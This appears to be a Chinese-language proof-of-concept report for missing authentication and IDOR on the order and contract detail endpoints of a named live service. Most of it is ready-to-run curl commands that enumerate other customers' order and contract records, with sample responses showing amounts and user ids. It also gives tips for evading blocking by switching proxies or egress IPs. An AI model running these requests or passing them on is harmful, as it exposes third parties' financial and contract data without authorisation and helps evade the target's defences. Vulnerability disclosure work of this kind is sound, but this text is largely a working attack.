# keledge apiphp 商务核心接口未授权读取 + IDOR（order/detail、contract/detail）

## 前置条件
- 无需任何登录态 / Token / 签名 / Cookie。
- 仅需知道订单 id（合同同理用合同 id），可从无鉴权的 log/list、message/list 等接口获取 id 线索。
- 目标：https://apiphp.keledge.com（可知平台 PHP 后端），必须 https 且 Host=apiphp.keledge.com。

## 请求/命令

### 1) 订单详情（漏鉴权 + IDOR）
```
curl -s "https://apiphp.keledge.com/v1/api/order/detail?id=445814879"
```
→ HTTP 200
```
{"Success":true,"Code":200,"Data":{"Id":445814879,"TotalMoney":19931.44,"Status":7,"UserId":274258008,"OrganizationId":445804412,"SaleMan":"<REDACTED>","UndiscountTotalMoney":15045.01,"PayType":...}}
```

### 2) 任意遍历其它订单 id（水平越权）
```
curl -s "https://apiphp.keledge.com/v1/api/order/detail?id=445790500"   # TotalMoney 73317.8 / SaleMan <REDACTED>
curl -s "https://apiphp.keledge.com/v1/api/order/detail?id=442277372"   # TotalMoney 158875.3 / SaleMan <REDACTED>
curl -s "https://apiphp.keledge.com/v1/api/order/detail?id=442964954"   # TotalMoney 10123.81 / SaleMan <REDACTED>
```
全部 HTTP 200 成功，返回不同数据。

### 3) 合同详情（漏鉴权 + IDOR）
```
curl -s "https://apiphp.keledge.com/v1/api/contract/detail?id=445804468"
```
→ HTTP 200
```
{"Success":true,"Code":200,"Data":{"Id":445804468,"Title":"<某机构>-2026年-99320","OrganizationId":445804412,"DutyMan":"<REDACTED>","Amount":99320,"StartDate":"2026-11-11","EndDate":"2026-12-31"}}
```

### 4) 对照（证明 list 有鉴权、detail 漏鉴权 → 垂直权限提升）
```
curl -s "https://apiphp.keledge.com/v1/api/order/list"      # 无 token → {"Success":false,"Code":34,"Description":"请登录"}
curl -s "https://apiphp.keledge.com/v1/api/contract/list"   # 无 token → Code34"请登录"；带普通用户 token → Code22"你无权操作，请联系系统管理员！"
```

## 判据
- detail 类接口无鉴权直接 200 且 Data 含 TotalMoney/Amount/SaleMan 等敏感字段 = 漏鉴权确认。
- 换不同 id 仍 200 且返回不同数据 = IDOR 水平越权确认。
- 同域 list 类接口返回 Code34/Code22 = 鉴权存在，反衬 detail 漏鉴权（垂直权限提升）。

## 失败时常见原因
- id 不存在/已删除 → Data 为空或 Success:false，换一个 id 或先从 log/list 取有效 id。
- 网络出口被封/风控 → 走记录代理或换出口 IP。
- 必须 https 且 Host=apiphp.keledge.com，否则可能被反代/网关拦截。